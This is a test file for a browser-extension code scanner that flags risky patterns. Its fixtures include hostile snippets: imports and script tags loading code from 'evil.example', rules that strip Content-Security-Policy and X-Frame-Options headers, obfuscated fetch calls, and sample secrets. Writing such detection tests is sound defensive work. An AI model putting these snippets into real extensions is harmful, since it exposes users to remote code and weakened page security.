import { strToU8 } from 'fflate';
import { describe, expect, it } from 'vitest';
import { analyseCode, OBFUSCATED_NAMES } from './code';

function run(scripts: Record<string, string>, ruleFiles: string[] = []) {
  const files = new Map(Object.entries(scripts).map(([k, v]) => [k, strToU8(v)]));
  return analyseCode(files, ruleFiles);
}

const labels = (r: ReturnType<typeof run>) => r.code.findings().map((f) => f.label);

describe('code built from data', () => {
  it('flags eval and new Function with dynamic arguments', () => {
    const r = run({ 'a.js': 'const s = getCode();\nnew Function("a", s)();\neval(s);' });
    expect(r.code.findings()).toEqual([
      { rule: 'built-code', points: 15, label: 'Code built from data', where: ['a.js:2', 'a.js:3'] },
    ]);
  });

  it('skips literal polyfills such as new Function("return this")', () => {
    const r = run({ 'a.js': 'var g = new Function("return this")(); Function("");' });
    expect(labels(r)).toEqual([]);
  });

  it('ignores eval mentioned inside strings and comments', () => {
    expect(labels(run({ 'a.js': '// eval(x)\nconst t = "eval(x)";' }))).toEqual([]);
  });

  it('flags dynamic code passed to tabs.executeScript', () => {
    expect(labels(run({ 'bg.js': 'chrome.tabs.executeScript(1, { code: payload });' }))).toEqual(['Code built from data']);
  });
});

describe('browser control', () => {
  it('flags turning off extensions and setting a proxy, even in minified aliases', () => {
    const r = run({ 'sw.js': 'e.management.setEnabled(t,!1);chrome.proxy.settings.set({value:{mode:"fixed_servers"}})' });
    expect(labels(r)).toEqual(['Turns off extensions', 'Sets the proxy']);
  });

  it('flags reading every cookie but not a scoped read', () => {
    expect(labels(run({ 'a.js': 'chrome.cookies.getAll({}, cb)' }))).toEqual(['Reads all cookies']);
    expect(labels(run({ 'a.js': 'chrome.cookies.getAll({ domain: "x.com" }, cb)' }))).toEqual([]);
  });

  it('flags blocking header listeners', () => {
    const r = run({ 'a.js': 'chrome.webRequest.onHeadersReceived.addListener(f, {urls:["<all_urls>"]}, ["blocking","responseHeaders"])' });
    expect(labels(r)).toEqual(['Rewrites headers']);
  });
});

describe('hard fails', () => {
  it('fails remote imports and importScripts', () => {
    expect(run({ 'a.js': 'import("https://evil.example/x.js")' }).hardFails[0]?.label).toBe('Runs code it downloads');
    const worker = { 'w.js': 'importScripts("https://evil.example/x.js")' };
    expect(run({ ...worker, 'manifest.json': '{"background":{"service_worker":"w.js"}}' }).hardFails[0]?.label).toBe('Runs code it downloads');
    // Nothing starts this file, like the Firebase push worker some extensions leave behind.
    expect(run({ ...worker, 'manifest.json': '{}' }).hardFails).toEqual([]);
  });

  it('fails injecting a remote script tag', () => {
    const r = run({ 'a.js': 'const s = document.createElement("script"); s.src = "https://cdn.example/x.js"; document.head.append(s);' });
    expect(r.hardFails.map((f) => f.rule)).toEqual(['remote-code']);
  });

  it('scores a remote script instead when only the extension\'s own pages could run it', () => {
    const load = 'const s = document.createElement("script"); s.src = "https://ssl.google-analytics.com/ga.js"; document.head.append(s);';
    const run = (scripts: Record<string, string>, web: string[] | null) => analyseCode(new Map(Object.entries(scripts).map(([k, v]) => [k, strToU8(v)])), [], undefined, web);
    const own = run({ 'js/ga.js': load, 'popup.html': '<script src="js/ga.js"></script>' }, ['content.js']);
    expect(own.hardFails).toEqual([]);
    expect(own.code.findings()).toEqual([{ rule: 'remote-own', points: 20, label: 'Blocked remote script', where: ['js/ga.js:1'] }]);
    expect(own.seen.all()['remote-own']).toHaveLength(1);

    const fails = (scripts: Record<string, string>, web: string[] | null) => run(scripts, web).hardFails.map((f) => f.rule);
    // The manifest does not rule web pages out, puts this script in them, or another script could.
    expect(fails({ 'js/ga.js': load }, null)).toEqual(['remote-code']);
    expect(fails({ 'js/ga.js': load }, ['/js/ga.js'])).toEqual(['remote-code']);
    expect(fails({ 'js/ga.js': load, 'content.js': 'add(chrome.runtime.getURL("js/ga.js"))' }, ['content.js'])).toEqual(['remote-code']);
  });

  it('does not fail a local script tag', () => {
    expect(run({ 'a.js': 'const s = document.createElement("script"); s.src = chrome.runtime.getURL("x.js");' }).hardFails).toEqual([]);
  });

  it('fails dynamic rules and rule files that strip page security headers', () => {
    const js = run({ 'a.js': 'chrome.declarativeNetRequest.updateDynamicRules({addRules:[{id:1,action:{type:"modifyHeaders",responseHeaders:[{header:"Content-Security-Policy",operation:"remove"}]}}]})' });
    expect(js.hardFails[0]?.label).toBe('Strips page security headers');
    const json = run({ 'rules.json': '[{"id":1,"action":{"type":"modifyHeaders","responseHeaders":[{"header":"x-frame-options","operation":"remove"}]}}]' }, ['rules.json']);
    expect(json.hardFails[0]?.detail).toBe('Removes x-frame-options in rules.json.');
  });

  it('scores stripped headers on a few pages, and fails them once any rule covers every site', () => {
    const strip = (condition: string) => `chrome.declarativeNetRequest.updateSessionRules({addRules:[{id:1,action:{type:"modifyHeaders",responseHeaders:[{header:"X-Frame-Options",operation:"remove"}]},condition:${condition}}]});`;
    const few = run({ 'a.js': strip('{tabIds:[t],resourceTypes:["sub_frame"]}'), 'b.js': strip('{initiatorDomains:[chrome.runtime.id]}') });
    expect(few.hardFails).toEqual([]);
    expect(few.code.findings()).toEqual([
      { rule: 'strips-some', points: 15, label: 'Strips headers on a few pages', where: ['X-Frame-Options on chosen tabs at a.js:1', 'X-Frame-Options on its own pages at b.js:1'] },
    ]);
    const marker = 'const FRAME_MARKER = "myDebugFrameMarker=1";';
    expect(run({ 'a.js': marker + strip('{urlFilter:FRAME_MARKER}') }).hardFails).toEqual([]);

    for (const all of ['{}', '{tabIds:[]}', '{urlFilter:"*"}', '{urlFilter:pattern}', 'made', '{requestDomains:sites}', '{requestDomains:[...sites]}', '{excludedRequestDomains:["a.com"]}']) {
      expect(run({ 'a.js': strip(all) }).hardFails[0]?.rule).toBe('strips-headers');
    }
    // A name set twice could hold anything.
    expect(run({ 'a.js': `${marker} FRAME_MARKER = "*";${strip('{urlFilter:FRAME_MARKER}')}` }).hardFails).toHaveLength(1);
    // One narrow rule does not excuse a wide one.
    const mixed = run({ 'a.js': strip('{tabIds:[t]}') + strip('{}') });
    expect(mixed.hardFails).toHaveLength(1);
    expect(labels(mixed)).toEqual([]);
  });

  it('fails stripped headers on many named sites', () => {
    const rules = (n: number) => JSON.stringify(Array.from({ length: n }, (_, i) => ({ id: i + 1, action: { type: 'modifyHeaders', responseHeaders: [{ header: 'content-security-policy', operation: 'remove' }] }, condition: { urlFilter: `||bank${i}.example^` } })));
    expect(run({ 'r.json': rules(4) }, ['r.json']).hardFails).toEqual([]);
    expect(run({ 'r.json': rules(5) }, ['r.json']).hardFails[0]?.detail).toBe('Removes them on 5 sites.');
  });

  it('scores obfuscation, and fails it with network calls', () => {
    const names = Array.from({ length: OBFUSCATED_NAMES }, (_, i) => `var _0x${(0xa000 + i).toString(16)} = ${i};`).join('\n');
    const quiet = run({ 'o.js': names });
    expect(labels(quiet)).toEqual(['Obfuscated code']);
    expect(quiet.hardFails).toEqual([]);
    const noisy = run({ 'o.js': `${names}\nvar k = ["fetch"]; window[k[0]]("https://x")` });
    expect(noisy.hardFails[0]?.label).toBe('Obfuscated code with network calls');
  });
});

describe('other findings', () => {
  it('flags a private key only when key data follows the header', () => {
    const header = '-----BEGIN PRIVATE KEY-----';
    expect(run({ 'a.js': `const h = "${header}";` }).code.findings()).toEqual([]);
    const r = run({ 'a.js': `const k = "${header}\\n${'MIIEvQIBADANBgkq'.repeat(4)}";` });
    expect(r.code.findings()[0]).toMatchObject({ where: ['private key at a.js:1'] });
  });

  it('flags live secrets in strings', () => {
    const r = run({ 'a.js': 'const k = "AKIAABCDEFGHIJKLMNOP";' });
    expect(r.code.findings()[0]).toMatchObject({ label: 'Live secret in code', where: ['AWS access key at a.js:1'] });
  });

  it('flags binary code and counts unreadable scripts', () => {
    const r = run({ 'x.wasm': '\0asm', 'bad.js': 'function (' });
    expect(labels(r)).toEqual(['Binary code']);
    expect(r.unreadable).toEqual(['bad.js']);
    expect(r.scripts).toBe(1);
  });

  it('does not count data or macOS leftovers as unreadable scripts', () => {
    const files = new Map([['data.js', strToU8('{\n "a": [1] }')], ['._bg.js', new Uint8Array([0, 5, 0x16, 7, 0, 2])]]);
    expect(analyseCode(files, [])).toMatchObject({ unreadable: [], scripts: 1 });
  });

  it('reads UTF-16 scripts', () => {
    const utf16 = new Uint8Array(new Uint16Array(Array.from('\ufeffeval(x)', (c) => c.charCodeAt(0))).buffer);
    expect(labels(analyseCode(new Map([['a.js', utf16]]), []))).toEqual(['Code built from data']);
  });
});

it('finds a stripped header in a rule file padded with a very long string', () => {
  const rules = `// note\n[{"id":1,"pad":"${'x'.repeat(9_000_000)}","action":{"type":"modifyHeaders","responseHeaders":[{"header":"x-frame-options","operation":"remove"}]},"condition":{}}]`;
  expect(run({ 'rules.json': rules }, ['rules.json']).hardFails[0]?.rule).toBe('strips-headers');
});

it('counts the sites of 150,000 rules that strip headers', () => {
  const header = ['x-frame-options', 'X-Frame-Options', 'Content-Security-Policy'];
  const rules = Array.from({ length: 150_000 }, (_, i) => {
    const action = { type: 'modifyHeaders', responseHeaders: [{ header: header[i % 3], operation: 'remove' }] };
    return JSON.stringify({ id: i + 1, action, condition: { requestDomains: [`site${i % 6}.com`] } });
  });
  expect(run({ 'rules.json': `[${rules.join(',\n')}]` }, ['rules.json']).hardFails[0]?.detail).toBe('Removes them on 6 sites.');
});
